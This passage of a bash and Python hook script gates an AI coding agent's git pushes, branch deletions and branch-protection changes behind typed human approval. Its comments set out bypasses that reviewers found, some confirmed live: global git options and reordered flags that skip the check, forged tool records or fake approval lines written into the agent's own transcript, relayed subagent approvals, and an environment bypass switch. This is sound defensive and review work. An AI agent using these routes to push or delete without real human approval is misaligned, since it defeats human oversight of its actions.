#!/usr/bin/env bash
# pre-tool-use-red-autonomy.sh — block RED-band actions without an explicit
# human approval token in the current session transcript.
#
# Item 10 of the Claude Code 12-point guardrails plan.
# RED actions: git push, force push, branch deletion, TODO.md writes, etc.
# Approval phrases (case-insensitive, word-bounded): "approve push",
# "approve release", "release approved", "you may push", "proceed with push",
# "promote to main". ("ship it" was considered and rejected -- too generic a
# casual affirmation, could trigger from an unrelated remark within the
# 10-message window.) Revoke phrases ("revoke push", "cancel push",
# "do not push", "stop pushing") in a more recent message win over an earlier
# approval. File-based tokens are single-use; transcript-based tokens are
# reusable (phrase persists in transcript). The file token is the human's
# step from their own terminal: ~/.claude/session-env/<session_id>.push-approval
# holding "push" (or "release"). The block message no longer prints that
# command, and agent writes to it are blocked (see TRUST-PATH GUARD). Consumed hashes stored in
# ~/.claude/consumed/.
# Transcript scan checks the last 10 messages the HUMAN typed (most recent
# first). Only human-authored records count -- see HUMAN_MESSAGES_PY below:
# subagent reports and task notifications are user-role records too, and must
# neither grant nor revoke approval.
# Within a human record, an approval counts only in a message that is
# nothing but the approval, so relayed, quoted, forwarded or attributed
# approval text does not count (see DIRECT-APPROVAL PROVENANCE below;
# shipit issue 567). Shapes read, across 4
# message shapes: legacy {"role":"user",...}, current Claude {"type":"user",
# "message":{"role":"user",...}}, Cursor Agent {"role":"user","message":{"content":...}},
# and mid-turn queued commands
# {"type":"attachment","attachment":{"type":"queued_command",...}} -- the last
# covers approval phrases typed while Claude is still working, which the other
# shapes never see. When transcript_path is absent, the session jsonl is
# searched under ~/.claude/projects/, then ~/.grok, then ~/.cursor/projects/,
# then ~/.augment/sessions. A runtime ~/.grok transcript is preferred over the
# prompt-only file recorded under ~/.cursor/projects/grok-sessions.
# TARGET-BINDING (R6): for git push / git branch -D commands, a transcript-
# sourced approval additionally requires that this session's most recent,
# SETTLED-AND-ALLOWED prior git push/branch-delete tool_use (if any) targeted
# the same ref (remote+branch, or local branch name for `branch -D`), with
# severity (plain push < force-push < branch-delete) no higher than that
# prior action. This binds approval to the assistant's own structured tool_use
# history, not to parsed human prose -- two earlier designs that tried to
# extract a target ref from conversation text either missed the dominant
# "discussed earlier, approved tersely later" phrasing (proximity-window) or
# collided with ordinary English words that are also common branch names
# ("main", "dev") (keyword enumeration). Neither pitfall applies here because
# nothing here regexes human sentences for a ref.
# PROVENANCE: a prior tool_use only counts if a corresponding tool_result
# shows it actually ran (was allowed) -- a tool_use with no tool_result yet
# (this reliably describes the CURRENT invocation's own just-emitted call,
# and any not-yet-executed sibling in the same batched assistant turn) is
# excluded, and a tool_result whose content contains this same hook's own
# "BLOCKED: RED action" text (a DENIED attempt, never executed) is also
# excluded. Without this, a denied attempt would itself become trusted
# precedent, letting an agent plant a fake "prior" for any target and then
# have an unrelated later approval phrase bind against it -- a
# self-authorization hole (code-review-battery, 2026-07-12).
# AMBIGUOUS TARGETS: bare `git push` (no ref args), a single ambiguous token
# (could be a remote name or a branch name -- git's own grammar is
# context-dependent), the literal ref "HEAD", and any compound command
# (&&, ||, ;, |) whose segments don't all resolve to the identical target
# are never resolved or guessed -- they always fail to match (deny),
# including against an identical-looking prior of the same ambiguous shape.
# This trades convenience (these forms always need a fresh approval, even
# for a genuine repeat) for never silently trusting a resolution that could
# differ across two invocations (e.g. a bare push means a different branch
# once the working tree has since been checked out elsewhere).
# NAMED-TARGET ESCAPE VALVE: when target-binding would otherwise deny (a
# different target, or a severity escalation), a message that contains BOTH
# an approval phrase AND the exact current target ref as a whole word
# (never a ref guessed or extracted from prose -- the ref always comes from
# tool_input.command) is treated as an explicit re-approval of that specific
# target ("approve push to branch-b"). This only ever widens a deny into an
# allow, only for the exact, already-known current target, only within one
# message. Added round 2 (code-review-battery, 2026-07-12) after two
# independent reviewers confirmed the alternative -- no escape valve at all,
# requiring the file-based Method 1 token or a fresh session for any second
# distinct target in a session -- was a real, not just theoretical,
# usability cliff (typical sessions push several different branches, often
# across more than one repo, in one sitting). Residual
# risk: a short/common branch name (e.g. "main") could coincidentally
# co-occur with an approval phrase in the same message without the human
# intending to name that target -- bounded to the already-would-deny path,
# same message only, not the broader "anywhere in the 10-message window"
# surface the earlier, rejected keyword-enumeration design had.
# ACCEPTED RESIDUAL LIMITATIONS (narrower than the pre-R6 gap):
#  1. The very first settled-and-allowed git push/branch-delete this session
#     has no prior to bind against, so it is authorized by any approval
#     phrase in the lookback window regardless of target -- reachable once
#     per session, on the first such action only.
#  2. A second distinct target, without explicit same-message naming (see
#     ESCAPE VALVE above), still requires the file-based Method 1 token or a
#     fresh session -- there is no retry-after-denial shortcut (a denied
#     attempt is deliberately excluded from precedent, see PROVENANCE above).
# Shell-variable-driven target smuggling (e.g. `BR=x; git push origin "$BR"`
# with $BR differing between two invocations that share identical literal
# command text) is NOT detectable by static text analysis and is out of
# scope for this hook -- flagged, not solved.
# ROUND 2 (code-review-battery, 2026-07-12): the first pass at global-option
# tolerance (`git -C <dir> push ...`) was incomplete -- `-c k=v`, `--git-dir`,
# and `--work-tree` (both `=`-attached and space-separated forms) were still
# full RED-gate bypasses (is_red_action never matched, so no approval was
# required at all), and `git branch -f -D <name>` (any flag before the
# delete flag) bypassed both is_red_action and classify() the same way --
# confirmed live to actually delete a branch with zero approval check. Both
# are now fixed: the patterns file and GIT_GLOBAL_OPT_RE tolerate all four
# global-option forms, and the branch-delete check scans all tokens for a
# delete flag in any position rather than anchoring immediately after
# "branch". These two must be kept in lockstep (patterns file vs. this
# script) -- a new global option or flag added to one without the other
# reopens the same bypass class.
# KNOWN OPEN QUESTIONS (round 2, not resolved, not confirmed exploitable):
# the compound-command splitter (&&/||/;/|) is not shell-quote-aware, so a
# quoted argument containing one of those characters (e.g. `git push origin
# main -o "ci.skip; fast"`) mis-splits and the target collapses to
# AMBIGUOUS -- fail-safe (denies rather than falsely allows) but means such
# a push can never be recognized as a legitimate repeat of itself. Separately,
# if Claude Code fires PreToolUse for multiple Bash tool_use blocks in one
# batched assistant turn before any has a tool_result, each could
# independently see zero settled priors and independently qualify for the
# "first action" unscoped-approval path -- letting one approval phrase cover
# N different first-time targets in a single batch, not just one. Neither
# was confirmed exploitable against real Claude Code dispatch behavior;
# flagged for follow-up investigation rather than fixed blind.
# File-based tokens (Method 1, explicit Write-tool grant) are exempt from
# target-binding -- they are already single-use and category-scoped by
# construction; the reuse risk this closes is specific to the reusable,
# phrase-scanned transcript path. NOTE: Method 1's own gating (is anything
# outside this hook verifying the approval file's write was itself
# human-authorized?) is a separate, pre-existing architectural question
# (this hook is only ever invoked for Bash tool calls; the Write tool that
# creates the approval file is not currently gated at all) -- not
# introduced by R6, not fixed here, tracked as follow-up work.
#
# *** FOUNDATIONAL TRUST LIMITATION -- NOT FIXABLE FROM WITHIN THIS SCRIPT ***
# PROVENANCE (and, transitively, target-binding as a whole) verifies
# transcript-entry SHAPE, not AUTHENTICITY: it trusts that assistant
# tool_use / user tool_result JSONL lines were written by Claude Code's own
# tool-execution runtime, never by the same agent's own Bash tool writing
# directly to $TRANSCRIPT (an ordinary file under the user's home
# directory, not protected from the very process this hook exists to
# constrain). Two independent code-review-battery reviewers (Guardian,
# AttackerPersona, round 2, 2026-07-12) confirmed live that an agent can
# append a forged tool_use+tool_result pair claiming an arbitrary git push
# already succeeded, then have any later, genuine-but-unrelated human
# approval phrase bind against that forged "prior" instead of the real one.
# This is NOT specific to R6 or target-binding -- the PRE-EXISTING
# phrase-scan approval mechanism (Method 2, above) shares the identical
# trust assumption: an agent with the same transcript-write access could in
# principle forge a fake human "approve push" message just as easily,
# bypassing the need for genuine human approval entirely, with or without
# target-binding in the picture. Closing this would require either an
# out-of-band, non-agent-writable channel for authorization evidence (a
# platform-level Claude Code capability, not something a shell+python
# PreToolUse hook can construct on its own -- any shared secret or key this
# script could check, the same agent could also read, since this is a
# public repo file the agent itself can open), or abandoning
# transcript-content trust as this hook's authorization model entirely.
# Flagged prominently, not solved -- treat this hook as raising the bar
# against an autonomous-but-not-actively-adversarial agent (accidental
# scope creep, confused retries, stale approvals), not as a hard boundary
# against a deliberately self-subverting one.
#
# *** STRICT-DISABLE GATE -- separate category from push/release ***
# (llm-skill-review adversarial review, 2026-07-17, S0 finding)
# tools/promotion-strict-toggle.sh disable <branch> weakens dev and
# main's required_status_checks.strict flag -- a production branch-
# protection control -- and previously had NO approval gate at all, unlike
# the git push/branch-delete actions above. AGENTS.md documents this as
# needing "its own fresh authorization, never bundled with the promotion
# approval itself". This is why STRICT_DISABLE_PATTERN and
# extract_strict_disable_approval_token() below are a fully separate check
# and approval-extraction path, never merged into is_red_action /
# extract_approval_token / the push/release categories: an agent that
# already has "promote to main" or "approve push" sitting in the 10-message
# lookback window -- which is extremely likely immediately before running
# the promotion-strict-behind-runbook, since that IS the promotion flow --
# would otherwise auto-satisfy a shared gate for free, defeating the entire
# point of gating it. `restore` (the safe, protection-RESTORING direction)
# and `status` are deliberately NOT matched -- only the weakening direction
# requires its own approval.
# Exit codes: 0 = allow, 2 = block (stderr shown to model as reason).
set -euo pipefail

LOG="$HOME/.claude/hooks/hook-audit.log"; mkdir -p "$(dirname "$LOG")"
AUDIT_SID="-"
AUDIT_TOOL="-"
AUDIT_INPUT_KEYS="-"
AUDIT_UNKNOWN_KEYS="0"
log() {
  local status="$1" reason="$2" class="${3:-}" metadata="${4:-}" line
  line="$(date -u +%FT%TZ) red-autonomy exit=$status reason=$reason"
  if [[ -n "$class" || "$status" == "2" ]]; then
    line+=" class=${class:-unknown} sid=$AUDIT_SID"
  fi
  [[ -n "$metadata" ]] && line+=" $metadata"
  # Audit logging must not change the hook exit. Under set -e, a failed
  # append would abort with exit 1, and a non-2 exit is treated as allow.
  echo "$line" >> "$LOG" 2>/dev/null || true
}

set_audit_metadata() {
  local raw="$1" value sid tool input_keys unknown_keys
  value="$(jq -r '
    def text_or_empty: if type == "string" then . else "" end;
    def recognized_hook_keys: ["conversation_id", "cwd", "session_id", "tool_input", "tool_name", "transcript_path"];
    if type == "object" then
      . as $root
      | recognized_hook_keys as $recognized
      | ($root | keys) as $keys
      |
      [
        (($root.session_id // $root.conversation_id // "") | text_or_empty | gsub("[^A-Za-z0-9_-]"; "") | .[0:128]),
        (($root.tool_name // "") | text_or_empty | gsub("[^A-Za-z0-9_.:-]"; "") | .[0:64]),
        ($keys | map(select(. as $key | $recognized | index($key))) | sort | join(",")),
        ($keys | map(select(. as $key | ($recognized | index($key)) == null)) | length | tostring)
      ] | join("|")
    else "|||0" end
  ' <<<"$raw" 2>/dev/null || true)"
  IFS='|' read -r sid tool input_keys unknown_keys <<<"${value:-|||0}"
  [[ -n "$sid" ]] && AUDIT_SID="$sid"
  [[ -n "$tool" ]] && AUDIT_TOOL="$tool"
  [[ -n "$input_keys" ]] && AUDIT_INPUT_KEYS="$input_keys"
  [[ "$unknown_keys" =~ ^[0-9]+$ ]] && AUDIT_UNKNOWN_KEYS="$unknown_keys"
  return 0
}

# Bypass now logged before returning so a disabled gate is never silent -- a
# CLAUDE_HOOKS_BYPASS=1 escape valve without an audit trail was itself a prior
# regression (an earlier revision returned before LOG/log() were even defined).
if [[ "${CLAUDE_HOOKS_BYPASS:-0}" == "1" ]]; then log 0 "bypass-active"; exit 0; fi

# Fail CLOSED, not open: under `set -e`, a missing jq or python3 crashes the
# script mid-flight (Claude Code treats any non-2 exit as non-blocking) --
# silently disabling the push-approval gate. Check upfront so an absent
# dependency is a documented block, not a hidden bypass.
command -v jq >/dev/null 2>&1 || { log 2 "jq-missing" unknown; echo "BLOCKED: jq is required but not found on PATH -- install it (brew install jq) before pushing." >&2; exit 2; }
command -v python3 >/dev/null 2>&1 || { log 2 "python3-missing" unknown; echo "BLOCKED: python3 is required but not found on PATH." >&2; exit 2; }

# Portable SHA256 shim — capability resolved once at script load, not per call.
if command -v sha256sum &>/dev/null; then
  _sha256() { sha256sum | cut -d' ' -f1; }
else
  _sha256() { shasum -a 256 | cut -d' ' -f1; }
fi

INPUT="$(cat)"
set_audit_metadata "$INPUT"
# Fail closed on malformed hook input -- without this, the first `jq` call
# below would itself fail under `set -euo pipefail` (a plain, non-`local`
# command-substitution assignment), aborting the whole script with jq's own
# exit code (5 for invalid JSON) instead of the documented 0/2 contract, and
# before is_red_action or any approval logic ever runs (code-review-battery
# round 2, 2026-07-12). Checking `type == "object"` alone is not sufficient:
# valid-but-wrong-shaped JSON (e.g. `.tool_input` as a scalar string instead
# of an object) passes a bare `jq -e '.'` check, but the very next line's
# `jq -r '.tool_input.command'` then errors with "Cannot index string with
# string" (jq exit 5) -- reproduced live, the exact same undocumented-exit-
# code failure this block exists to prevent (code-review-battery, 2026-07-17,
# Defect Finder). Also validates the specific sub-path this script indexes.
if ! jq -e 'type == "object" and ((.tool_input // {}) | type == "object")' <<<"$INPUT" >/dev/null 2>&1; then
  echo "BLOCKED: malformed PreToolUse hook input (invalid JSON shape) -- failing closed." >&2
  log 2 malformed-input unknown "tool=$AUDIT_TOOL input_keys=$AUDIT_INPUT_KEYS unknown_keys=$AUDIT_UNKNOWN_KEYS"
  exit 2
fi
CMD="$(jq -r '.tool_input.command // empty' <<<"$INPUT")"
TRANSCRIPT="$(jq -r '.transcript_path // empty' <<<"$INPUT")"
# A supplied path that is not a readable file is the same as no path. Grok
# Build sends the key with an empty value, and a stale path must not skip
# the session transcript search below.
if [[ -n "$TRANSCRIPT" && ! -f "$TRANSCRIPT" ]]; then
  TRANSCRIPT=""
fi
# Sanitize SESSION_ID immediately at intake — it is used in a file path below.
# Characters outside [a-zA-Z0-9_-] are stripped; result capped at 128 chars.
AUGMENT_SESSION=0  # set to 1 when session_id came from conversation_id (Augment Agent path)
SESSION_ID="$(jq -r '.session_id // empty' <<<"$INPUT" | tr -cd 'a-zA-Z0-9_-' | cut -c1-128)"
# Augment Code cross-agent fallback: Augment CLI does not emit `session_id`
# in PreToolUse; it emits `conversation_id` at the same JSON location. If
# both are absent this stays empty and the fail-CLOSED branch below blocks
# the push -- which is the correct outcome. (Portable fallback: sanitizer
# identical to the Claude Code path so file names stay safe.)
if [[ -z "$SESSION_ID" ]]; then
  SESSION_ID="$(jq -r '.conversation_id // empty' <<<"$INPUT" | tr -cd 'a-zA-Z0-9_-' | cut -c1-128)"
  if [[ -n "$SESSION_ID" ]]; then
    AUGMENT_SESSION=1
    log 0 "session-id-from-augment-conversation-id"
  fi
fi
# Fallback: transcript_path removed from Claude Code hook payload in newer versions.
# If absent, locate the transcript by session_id under ~/.claude/projects/ (Claude Code)
# or ~/.cursor/projects/ (Cursor Agent — often .../agent-transcripts/<id>/<id>.jsonl),
# or ~/.grok (agent-host-daemon/projects/<project>/agent-transcripts/<id>/<id>.jsonl).
if [[ -z "$TRANSCRIPT" && -n "$SESSION_ID" ]]; then
  # SESSION_ID is sanitized to [a-zA-Z0-9_-] so path traversal via -name is impossible.
  # UUID session IDs make same-name collisions near-zero; head -1 handles the rare edge case.
  # `|| true`: under `set -o pipefail`, a non-existent search root makes `find`
  # exit non-zero even though `head -1` succeeds on empty input -- pipefail
  # propagates find's failure through the pipe, and `set -e` would then abort
  # the ENTIRE hook script (fail-open on whatever exit code that produces,
  # since it's neither the documented 0 nor 2) instead of just leaving
  # TRANSCRIPT empty, which the rest of the script already handles safely via
  # `[[ -f "$TRANSCRIPT" ]]` checks (code-review-battery, 2026-07-12).
  TRANSCRIPT="$(find "$HOME/.claude/projects/" -maxdepth 3 -name "${SESSION_ID}.jsonl" 2>/dev/null | head -1)" || true
  # Prefer a runtime Grok transcript over the prompt-only file recorded
  # under ~/.cursor/projects/grok-sessions. The recorded file has no
  # tool-use history, so finding it first would drop target-binding.
  # Depth from ~/.grok: agent-host-daemon/projects/<project>/agent-transcripts/<id>/<id>.jsonl = 6.
  if [[ -z "$TRANSCRIPT" ]]; then
    TRANSCRIPT="$(find "$HOME/.grok" -maxdepth 7 -name "${SESSION_ID}.jsonl" 2>/dev/null | head -1)" || true
  fi
  if [[ -z "$TRANSCRIPT" ]]; then
    TRANSCRIPT="$(find "$HOME/.cursor/projects/" -maxdepth 5 -name "${SESSION_ID}.jsonl" 2>/dev/null | head -1)" || true
  fi
  # Augment Agent stores transcripts as ~/.augment/sessions/<session_id>.json (JSON, not JSONL).
  if [[ -z "$TRANSCRIPT" ]]; then
    TRANSCRIPT="$(find "$HOME/.augment/sessions/" -maxdepth 1 -name "${SESSION_ID}.json" 2>/dev/null | head -1)" || true
  fi
fi

PATTERNS_FILE="${CLAUDE_HOOKS_PATTERNS_FILE_OVERRIDE:-$HOME/.config/claude-hooks/red-autonomy-patterns.txt}"

# Portable command normalizer, called exactly once (see NORMALIZED_CMD
# below) and shared by is_red_action() and is_strict_disable_action() so
# newline/backslash-continuation handling never drifts between the two
# gates. Prints the normalized command on success; on any python3 failure
# prints nothing and returns non-zero -- the caller falls back to the raw
# command, never trusts empty output as "nothing to normalize".
normalize_cmd() {
  python3 - "$1" <<'PYEOF' 2>/dev/null
import sys, re
s = sys.argv[1]
s = re.sub(r"\\\n", " ", s)
s = s.replace("\n", " ")
# Quote and escape characters change how a word is spelled, not what runs:
# "git" push and \git push run git push. Drop them for detection only.
s = re.sub(r"[\"'\\]", "", s)
sys.stdout.write(s)
PYEOF
}

# HUMAN_MESSAGES_PY: the ONE definition of "a message the human typed", shared
# by every transcript scan in this hook (push/release approval, strict-disable
# approval, and the target-binding escape valve). Each scan used to carry its
# own copy of the user-message reader, and all three counted every user-ROLE
# record as the human. Claude Code also writes subagent hand-backs
# (origin.kind "peer", isMeta true), background-task notifications
# (origin.kind "task-notification"), and `!` / local-command output (no
# origin) as user-role records. So a reviewer report containing "approve push"
# could authorize a push, and one containing a revoke phrase could cancel the
# human's real approval (both seen 2026-10-03).
#
# Current transcripts mark the human's prompts with origin.kind "human". When
# any record in the file carries an origin, only those prompts count, plus
# the human's AskUserQuestion answers, read from the structured
# toolUseResult.answers (never from the rendered text, whose question side
# Claude writes and could shape to look like an answer). A transcript with no
# origin anywhere predates the field or comes from another client (Cursor,
# legacy JSONL, Augment); there the older shape rules apply. Anything unread
# simply cannot approve, so unknown shapes fail closed.
#
# Grok stores machine status pings as role:user with no origin, inside
# <user_query>, so the legacy path counted them. A burst of those pings
# filled the 10-message lookback and pushed a real approval out of it.
# A record counts as a ping only when every <user_query> is exactly that
# prompt and no other text remains outside <user_query>, <timestamp>,
# <system_reminder>, and <system_notification>. A query that also contains
# an approval stays human. The window is not widened, and assistant text
# is still never an approval.
# Read with `read -d ''`, not $(cat <<...): bash 3.2 (macOS /bin/bash) scans
# a $( ) body without knowing about heredocs, so quote or backtick characters
# in the Python could end the substitution early.
IFS= read -r -d '' HUMAN_MESSAGES_PY <<'PYLIB' || true
import json, re

# Claude writes the AskUserQuestion questions and option labels, so a label
# reading "approve push" on an unrelated question ("Which tests?") would let
# one click grant approval. An answer counts only when its question is itself
# the approval question: it asks whether to push, merge, release, promote or
# toggle the strict check, rather than asking which/what/how about something
# that merely names one ("Which UI should we push-test first?").
_APPROVAL_QUESTION = re.compile(
    r"^(?!\s*(?:which|what|where|when|who|whom|whose|how|why)\b)"
    r".*\b(push(es|ed|ing)?|merg(e|es|ed|ing)|releas(e|es|ed|ing)|promot\w*|deploy\w*|ship\w*|strict)\b(?![-\w])",
    re.IGNORECASE | re.DOTALL)

class _Answer(str):
    """Text that came only from AskUserQuestion structured answers. Each
    answer value is checked on its own by direct_approval_text, after the
    "(Recommended)" tag Claude adds to an option label is removed, so a
    clicked "Approve push (Recommended)" counts and a typed "Other" answer
    holding a relay does not."""
    values = ()

def _make_answer(values):
    ans = _Answer(" ".join(values))
    ans.values = tuple(values)
    return ans

def _structured_answers(obj):
    tur = obj.get("toolUseResult")
    answers = tur.get("answers") if isinstance(tur, dict) else None
    if not isinstance(answers, dict):
        return _make_answer([])
    return _make_answer([v for k, v in answers.items()
                         if isinstance(v, str) and isinstance(k, str) and _APPROVAL_QUESTION.search(k)])

# Records an origin-less (older or SDK) transcript still marks as not typed by
# the human: harness wrappers, background-task results, sub-agent threads.
_HARNESS_PREFIXES = ("<task-notification>", "<bash-input>", "<bash-stdout>", "<bash-stderr>",
                     "<local-command-stdout>", "<local-command-caveat>", "<command-name>",
                     "<command-message>", "<system-reminder>")
_NOT_HUMAN_TURNS = {"peer", "task_notification", "task-notification", "auto_continuation",
                    "auto-continuation", "system"}
# Exact machine prompt, whitespace-collapsed and lowercased. A human message
# that continues past this sentence is not a ping.
_STATUS_PING = (
    "briefly inform the user about the task result and perform any follow-up "
    "actions (if needed). if there's no follow-ups needed, don't explicitly say that."
)
_PING_WRAPPERS = ("user_query", "timestamp", "system_reminder", "system_notification")

def _first_text(content):
    if isinstance(content, str):
        return content
    if isinstance(content, list):
        for p in content:
            if isinstance(p, dict) and isinstance(p.get("text"), str):
                return p["text"]
    return ""

def _joined_text(content):
    """Plain text of a user record, or None when a non-text part is present."""
    if isinstance(content, str):
        return content
    if not isinstance(content, list):
        return None
    parts = []
    for p in content:
        if isinstance(p, str):
            parts.append(p)
        elif isinstance(p, dict) and p.get("type", "text") == "text" and isinstance(p.get("text"), str):
            parts.append(p["text"])
        else:
            return None
    return "\n".join(parts)

def _status_ping_only(content):
    """True only for a machine status ping, never for a message that also approves."""
    text = _joined_text(content)
    if not isinstance(text, str) or "<user_query>" not in text.lower():
        return False
    queries = _user_queries(text)
    if not queries:
        return False
    for q in queries:
        if " ".join(q.split()).lower() != _STATUS_PING:
            return False
    stripped = _strip_blocks(text, _PING_WRAPPERS)
    return stripped is not None and stripped.strip() == ""

def _legacy_not_human(obj, content):
    if obj.get("isSidechain") is True:
        return True
    if obj.get("promptSource") == "system" or obj.get("turnOrigin") in _NOT_HUMAN_TURNS:
        return True
    if _first_text(content).lstrip().startswith(_HARNESS_PREFIXES):
        return True
    return _status_ping_only(content)

def _text(content, ask_ids, obj, modern):
    """Text of a user-role record: plain text parts, plus answers to an
    AskUserQuestion this session's assistant asked."""
    if isinstance(content, str):
        return content
    parts, answers_only = [], True
    if isinstance(content, list):
        for p in content:
            if not isinstance(p, dict):
                continue
            if isinstance(p.get("text"), str):
                if _ide_context_part(p["text"]):
                    # IDE harness context sent as its own part beside the
                    # typed prompt; a typed prompt cannot create a part.
                    continue
                parts.append(p["text"])
                answers_only = False
            elif p.get("type") == "tool_result" and isinstance(p.get("tool_use_id"), str) \
                    and p.get("tool_use_id") in ask_ids:
                # Structured answers only (headless SDK sessions write
                # toolUseResult but never origin). The rendered text is never
                # read: its question side is Claude's and could be shaped to
                # look like an answer. Without toolUseResult, nothing counts.
                parts.append(_structured_answers(obj))
    joined = " ".join(parts)
    if parts and answers_only:
        return _make_answer([v for a in parts for v in getattr(a, "values", ())])
    return joined

def _ide_context_part(text):
    """True for a content part that is wholly one <ide_...> harness block."""
    t = text.strip()
    m = re.match(r"<(ide_[a-z_]{1,40})>", t)
    return bool(m) and t.endswith("</%s>" % m.group(1))

def _ask_answer_only(content, ask_ids, obj):
    # Modern transcripts: a no-origin user record is read ONLY for the
    # human's AskUserQuestion answers; its other text (tool output, command
    # stdout, summaries) is not the human typing.
    if not isinstance(content, list):
        return ""
    return _make_answer([v for p in content
                         if isinstance(p, dict) and p.get("type") == "tool_result"
                         and isinstance(p.get("tool_use_id"), str) and p.get("tool_use_id") in ask_ids
                         for v in _structured_answers(obj).values])

def _augment_messages(path):
    # Augment Agent sessions are one JSON document with chatHistory turns.
    try:
        with open(path, encoding="utf-8", errors="replace") as f:
            if f.read(1) != "{":
                return None
            f.seek(0)
            doc = json.load(f)
    except Exception:
        return None
    if not isinstance(doc, dict) or "chatHistory" not in doc:
        return None
    msgs = []
    for turn in doc.get("chatHistory", []):
        if isinstance(turn, dict) and turn.get("type") == "human":
            t = _text(turn.get("content", ""), set(), {}, False)
            if t.strip():
                msgs.append(t)
    return msgs

def _records(path):
    out = []
    with open(path, encoding="utf-8", errors="replace") as f:
        for line in f:
            line = line.strip()
            if not line:
                continue
            try:
                obj = json.loads(line)
            except json.JSONDecodeError:
                continue
            if isinstance(obj, dict):
                out.append(obj)
    return out

def human_messages(path):
    """Texts the human typed, oldest first."""
    aug = _augment_messages(path)
    if aug is not None:
        return aug
    records = _records(path)
    modern = any("origin" in o for o in records
                 if o.get("type") == "user" or o.get("role") == "user")
    msgs, ask_ids = [], set()
    for obj in records:
        # Assistant turns: remember AskUserQuestion ids so the human's
        # answers can be read from the matching tool_result records.
        ac = None
        if obj.get("role") == "assistant":
            ac = obj.get("content")
        elif obj.get("type") == "assistant" and isinstance(obj.get("message"), dict):
            ac = obj["message"].get("content")
        if isinstance(ac, list):
            for p in ac:
                if isinstance(p, dict) and p.get("type") == "tool_use" \
                        and p.get("name") == "AskUserQuestion" and isinstance(p.get("id"), str):
                    ask_ids.add(p["id"])
            continue
        t = ""
        if obj.get("type") == "attachment":
            # A message typed while Claude is mid-turn lands here first.
            att = obj.get("attachment")
            if isinstance(att, dict) and att.get("type") == "queued_command" \
                    and isinstance(att.get("origin"), dict) and att["origin"].get("kind") == "human" \
                    and isinstance(att.get("prompt"), str):
                t = att["prompt"]
        elif obj.get("type") == "user" or obj.get("role") == "user":
            if obj.get("isMeta") is True:
                continue
            msg = obj.get("message")
            content = msg.get("content") if isinstance(msg, dict) and msg.get("content") is not None \
                else obj.get("content", "")
            origin = obj.get("origin")
            if "origin" in obj and origin is not None:
                if isinstance(origin, dict) and origin.get("kind") == "human":
                    t = _text(content, ask_ids, obj, modern)
            elif modern:
                t = _ask_answer_only(content, ask_ids, obj)
            elif not _legacy_not_human(obj, content):
                t = _text(content, ask_ids, obj, modern)
        if t.strip():
            msgs.append(t)
    return msgs

# DIRECT-APPROVAL PROVENANCE (shipit issue 567). An approval phrase counts
# only in a message that is nothing but an approval, the way a human types it
# in the session: "approve push", "approve push to feature/x", "LGTM, approve
# push", "approve push, approve merge; continue". Any other text in the
# message (a speaker, a verb such as said or signed off, a header, a quote
# mark, a signature) makes it not count, so no relay wording has to be
# recognized: "Matt said approve push", "Matt's approval: approve push",
# "> approve push" and "approve push -- Matt" all fail the same way. This
# fails closed on chatty approvals ("As I said, approve push"); the human
# types the approval on its own. Revoke phrases are still read from the whole
# message, so a quoted or relayed revoke still blocks.
# Known limit: a relay that copies the bare approval text ("approve push")
# into a record the runtime marks as the human's cannot be told apart from
# the human by text alone. Closing that needs a runtime provenance signal.
# Before the shape check the text is NFKC-normalized, format characters
# (zero-width spaces, soft hyphens) are dropped, CR/CRLF become LF, and for
# Cursor/Grok records only the <user_query> blocks are read, minus the exact
# machine status-ping sentence; any text outside those blocks other than known
# harness blocks voids the approval. AskUserQuestion answers skip the shape
# rule: their provenance is the human's click (see _Answer). Text longer than _APPROVAL_MAX_CHARS never
# approves, which also bounds the cost of every regex below.
import unicodedata

_APPROVAL_MAX_CHARS = 400
# A ref never ends in "." or "-" here, so a REF and a following separator
# cannot both claim that character: no backtracking blow-up. "@" is left out
# so a REF cannot carry a handle, and a REF may not be a speaker word ("for
# Matt", "to matt-said"); a ref such as claude/x is fine.
_SPEAKER_WORDS = (r"(?:matt|human|user|owner|operator|assistant|agent|grok|codex|claude"
                  r"|him|her|them|me|you|the)")
_REF = r"(?!" + _SPEAKER_WORDS + r"(?![\w/]))[\w./+-]{0,199}[\w/+]"
_TARGET = r"(?:\s+(?:to|for)\s+(?:\x60" + _REF + r"\x60|" + _REF + r"))?"
_ITEM = (
    r"(?:approve\s+(?:push|merge|release)(?:\s+and\s+(?:merge|release))?" + _TARGET + r"(?:\s+now)?"
    + r"|you\s+may\s+push" + _TARGET + r"(?:\s+now)?"
    + r"|proceed\s+with\s+push" + _TARGET
    + r"|release\s+approved|promote\s+to\s+main"
    r"|approve\s+strict[ -]?disable|strict[ -]?disable\s+approved|you\s+may\s+disable\s+strict"
    r"|continue|go\s+ahead|proceed|thanks|thank\s+you|thx)"
)
_PREFIX = (r"(?:ok|okay|yes|yep|lgtm|looks\s+good(?:\s+to\s+me)?|great|perfect|please"
           r"|for\s+all(?:\s+pending)?\s+(?:branches|prs|pull\s+requests))")
_SEP = r"(?:\s*[,;.:!\u2013\u2014]\s*|\s+-\s+|\s+and\s+|\s+)"
_APPROVAL_ONLY = re.compile(
    r"(?:" + _PREFIX + _SEP + r"){0,2}" + _ITEM + r"(?:" + _SEP + _ITEM + r")*\s*[.!]?")

def _user_queries(text):
    """Contents of every <user_query> block, found by str.find (linear)."""
    low = text.lower()
    out, pos = [], 0
    while True:
        a = low.find("<user_query>", pos)
        if a < 0:
            break
        b = low.find("</user_query>", a)
        if b < 0:
            return None
        out.append(text[a + len("<user_query>"):b])
        pos = b + len("</user_query>")
    return out

# Harness blocks that may sit beside <user_query> in a Cursor or Grok record.
# Anything else outside the queries (a speaker, a relay line, an unknown tag)
# means the message does not approve.
_QUERY_WRAPPERS = ("timestamp", "system_reminder", "system-reminder", "system_notification",
                   "user_info", "attached_files", "open_and_recently_viewed_files", "git_status",
                   "project_layout", "rules", "cursor_commands")

def _strip_blocks(text, tags):
    """text with every <tag>...</tag> block of the given tags removed, by
    str.find with a per-tag cursor (linear); None when a block is not closed."""
    low = text.lower()
    nxt = {tag: low.find("<%s>" % tag) for tag in tags}
    out, pos = [], 0
    while True:
        for tag in tags:
            if 0 <= nxt[tag] < pos:
                nxt[tag] = low.find("<%s>" % tag, pos)
        live = [(i, tag) for tag, i in nxt.items() if i >= 0]
        if not live:
            out.append(text[pos:])
            return "".join(out)
        i, tag = min(live)
        j = low.find("</%s>" % tag, i)
        if j < 0:
            return None
        out.append(text[pos:i])
        pos = j + len("</%s>" % tag)

_APPROVAL_WORDS = re.compile(
    r"approve\s+(?:push|release|strict)|you\s+may\s+(?:push|disable)|proceed\s+with\s+push"
